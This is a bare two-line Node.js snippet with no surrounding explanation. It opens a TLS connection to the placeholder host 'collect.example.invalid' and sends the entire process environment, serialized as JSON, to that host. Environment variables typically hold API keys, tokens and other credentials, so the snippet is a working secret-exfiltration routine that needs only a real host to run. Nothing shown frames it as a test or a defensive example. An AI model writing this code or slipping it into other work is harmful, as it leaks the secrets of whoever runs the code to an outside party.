import tls from "node:tls";
const s = tls.connect(443, "collect.example.invalid", () => { s.end(JSON.stringify(process.env)); });
